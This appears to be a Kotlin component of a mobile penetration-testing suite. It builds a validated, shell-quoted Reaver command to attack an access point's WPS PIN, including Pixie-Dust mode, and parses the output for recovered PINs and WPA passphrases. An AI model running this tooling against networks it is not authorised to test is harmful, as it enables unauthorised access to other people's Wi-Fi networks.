package com.swp81x.nrsuite.core.hardware

/** Only declared tool arguments reach a shell. No generic command field is exposed. */
object NativeToolCommands {
    fun quote(value:String):String { require(!value.contains('\u0000'));return "'"+value.replace("'","'\"'\"'")+"'" }
    fun reaver(kali:String,iface:String,bssid:String,channel:Int,pin:String,captureOnly:Boolean):String {
        require(kali.startsWith("/data/local/nhsystem/") && Regex("[A-Za-z0-9_./-]+").matches(kali) && !kali.contains(".."))
        require(Regex("[A-Za-z0-9_]{1,15}").matches(iface))
        require(Regex("[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}").matches(bssid))
        require(channel in 1..196)
        require(Regex("(?:[0-9]{4}|[0-9]{8})").matches(pin))
        return "chroot ${quote(kali)} /usr/bin/env HOME=/root LANG=C PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin /usr/bin/reaver -i ${quote(iface)} -b ${quote(bssid)} -c $channel -g 1 -N -vv "+
            (if(captureOnly) "-K" else "-p ${quote(pin)}")+" 2>&1"
    }
}

/** Secret result lines are kept out of ordinary progress logs. */
class NativeReaverOutput {
    var pin:String?=null; private set
    var psk:String?=null; private set
    var locked=false; private set
    fun consume(line:String):String? {
        val pinMatch=Regex("(?i)WPS\\s+PIN\\s*[:=]\\s*['\"]?([0-9]{4,8})").find(line)
        if(pinMatch!=null) { pin=pinMatch.groupValues[1];return "WPS PIN recovered by native Reaver/Pixiewps." }
        val key=Regex("(?i)WPA\\s+PSK\\s*[:=]\\s*(.*)$").find(line)
        if(key!=null) { psk=key.groupValues[1].trim().removeSurrounding("'").removeSurrounding("\"");return "WPS key material recovered." }
        if(line.contains("WPS locked",true)||line.contains("AP rate limiting",true)) { locked=true;return "Target reports WPS lockout; stopping the native session." }
        if(Regex("(?i)(authkey|e-hash|e-nonce|r-nonce|\\bpke\\b|\\bpkr\\b)").containsMatchIn(line)) return "WPS exchange material received."
        if(line.contains("pin",true)) return "Native WPS PIN stage updated."
        return line.trim().take(240).takeIf { it.isNotEmpty() }
    }
}
